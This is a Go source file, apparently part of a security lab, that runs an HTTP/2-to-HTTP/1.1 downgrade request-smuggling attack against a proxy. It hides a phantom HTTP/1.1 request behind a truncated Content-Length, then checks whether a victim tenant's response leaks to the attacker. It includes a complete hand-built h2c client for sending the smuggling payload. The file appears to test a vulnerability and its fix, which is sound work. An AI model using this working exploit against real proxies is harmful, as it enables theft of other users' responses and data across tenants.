package lab

import (
	"bytes"
	"fmt"
	"io"
	"net"
	"strconv"
	"strings"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
)

// RunDowngradeScenario executes the HTTP/2 -> HTTP/1.1 downgrade
// desync scenario against the downgrade proxy at proxyAddr, using the
// same three-step shape and the same tenant markers as RunScenario:
//
//	(a) the attacker sends an HTTP/2 request whose declared
//	    Content-Length covers only a prefix of the DATA payload; the
//	    remaining bytes are a complete second HTTP/1.1 request (a
//	    "phantom" request). A downgrade proxy that copies the declared
//	    Content-Length verbatim but forwards the whole stream leaves
//	    the phantom request on the shared backend connection, and its
//	    response pending there.
//	(b) a victim tenant sends a normal, well-formed HTTP/2 request.
//	(c) the attacker sends a normal request and checks whether the
//	    response it gets is actually the victim's.
func RunDowngradeScenario(proxyAddr string) (*ScenarioResult, error) {
	res := &ScenarioResult{}

	poison, err := sendH2Poison(proxyAddr)
	if err != nil {
		return nil, fmt.Errorf("poison step: %w", err)
	}
	res.PoisonTranscript = poison

	victimBody := `{"tenant":"VICTIM","prompt":"victim-confidential-prompt"}`
	victim, err := sendH2Normal(proxyAddr, victimBody)
	if err != nil {
		return nil, fmt.Errorf("victim step: %w", err)
	}
	res.VictimResponse = victim

	attackerBody := `{"tenant":"ATTACKER","prompt":"attacker-prompt"}`
	attacker, err := sendH2Normal(proxyAddr, attackerBody)
	if err != nil {
		return nil, fmt.Errorf("attacker step: %w", err)
	}
	res.AttackerResponse = attacker

	res.Leak = strings.Contains(attacker, MarkerFor("VICTIM"))
	res.VictimGotOwnMarker = strings.Contains(victim, MarkerFor("VICTIM"))
	res.AttackerGotOwnMarker = strings.Contains(attacker, MarkerFor("ATTACKER"))
	return res, nil
}

// sendH2Poison performs step (a): one HTTP/2 request whose declared
// Content-Length is only the length of a throwaway prefix, while the
// DATA payload is prefix + a complete phantom HTTP/1.1 request for the
// attacker's own tenant. Against the fixed proxy the request is
// rejected at the boundary and nothing reaches the backend.
func sendH2Poison(proxyAddr string) (string, error) {
	prefix := `{"tenant":"ATTACKER","prompt":"poi` // exactly the declared body
	phantomBody := `{"tenant":"ATTACKER","prompt":"phantom-request"}`
	phantom := fmt.Sprintf("POST /v1/stream HTTP/1.1\r\nHost: lab\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s",
		len(phantomBody), phantomBody)
	payload := []byte(prefix + phantom)

	fields := []hpack.HeaderField{
		{Name: "content-type", Value: "application/json"},
		{Name: "content-length", Value: strconv.Itoa(len(prefix))},
	}
	status, body, err := h2RoundTrip(proxyAddr, fields, payload)
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("h2 response :status %d\n%s", status, body), nil
}

// sendH2Normal performs a well-formed HTTP/2 streaming request
// (declared Content-Length matches the DATA payload) and returns a
// transcript of the response.
func sendH2Normal(proxyAddr, jsonBody string) (string, error) {
	fields := []hpack.HeaderField{
		{Name: "content-type", Value: "application/json"},
		{Name: "content-length", Value: strconv.Itoa(len(jsonBody))},
	}
	status, body, err := h2RoundTrip(proxyAddr, fields, []byte(jsonBody))
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("h2 response :status %d\n%s", status, body), nil
}

// h2RoundTrip performs one h2c (prior-knowledge) request/response
// exchange on a fresh connection: connection preface, SETTINGS, one
// HEADERS block, DATA frames, then reads frames until the response
// stream ends. It returns the response :status and the reassembled
// DATA payload.
func h2RoundTrip(proxyAddr string, fields []hpack.HeaderField, payload []byte) (int, []byte, error) {
	conn, err := net.Dial("tcp", proxyAddr)
	if err != nil {
		return 0, nil, err
	}
	defer closeQuietly(conn)
	_ = conn.SetDeadline(time.Now().Add(10 * time.Second))

	if _, err := io.WriteString(conn, http2.ClientPreface); err != nil {
		return 0, nil, err
	}
	fr := http2.NewFramer(conn, conn)
	fr.ReadMetaHeaders = hpack.NewDecoder(4096, nil)
	if err := fr.WriteSettings(); err != nil {
		return 0, nil, err
	}

	const streamID = 1
	var hb bytes.Buffer
	enc := hpack.NewEncoder(&hb)
	pseudo := []hpack.HeaderField{
		{Name: ":method", Value: "POST"},
		{Name: ":path", Value: "/v1/stream"},
		{Name: ":scheme", Value: "http"},
		{Name: ":authority", Value: "lab"},
	}
	for _, f := range append(pseudo, fields...) {
		if err := enc.WriteField(f); err != nil {
			return 0, nil, err
		}
	}
	if err := fr.WriteHeaders(http2.HeadersFrameParam{
		StreamID:      streamID,
		BlockFragment: hb.Bytes(),
		EndHeaders:    true,
		EndStream:     len(payload) == 0,
	}); err != nil {
		return 0, nil, err
	}
	for off := 0; off < len(payload); {
		n := 16384
		if rem := len(payload) - off; rem < n {
			n = rem
		}
		if err := fr.WriteData(streamID, off+n == len(payload), payload[off:off+n]); err != nil {
			return 0, nil, err
		}
		off += n
	}

	status := 0
	var body []byte
	for {
		frame, err := fr.ReadFrame()
		if err != nil {
			return status, body, err
		}
		switch f := frame.(type) {
		case *http2.SettingsFrame:
			if !f.IsAck() {
				if err := fr.WriteSettingsAck(); err != nil {
					return status, body, err
				}
			}
		case *http2.PingFrame:
			if err := fr.WritePing(true, f.Data); err != nil {
				return status, body, err
			}
		case *http2.MetaHeadersFrame:
			if f.StreamID != streamID {
				continue
			}
			if s := f.PseudoValue("status"); s != "" {
				status, _ = strconv.Atoi(s)
			}
			if f.StreamEnded() {
				return status, body, nil
			}
		case *http2.DataFrame:
			if f.StreamID != streamID {
				continue
			}
			body = append(body, f.Data()...)
			if f.StreamEnded() {
				return status, body, nil
			}
		case *http2.RSTStreamFrame:
			if f.StreamID == streamID {
				return status, body, fmt.Errorf("stream reset by proxy (code %v)", f.ErrCode)
			}
		case *http2.GoAwayFrame:
			return status, body, fmt.Errorf("goaway from proxy (code %v)", f.ErrCode)
		}
	}
}
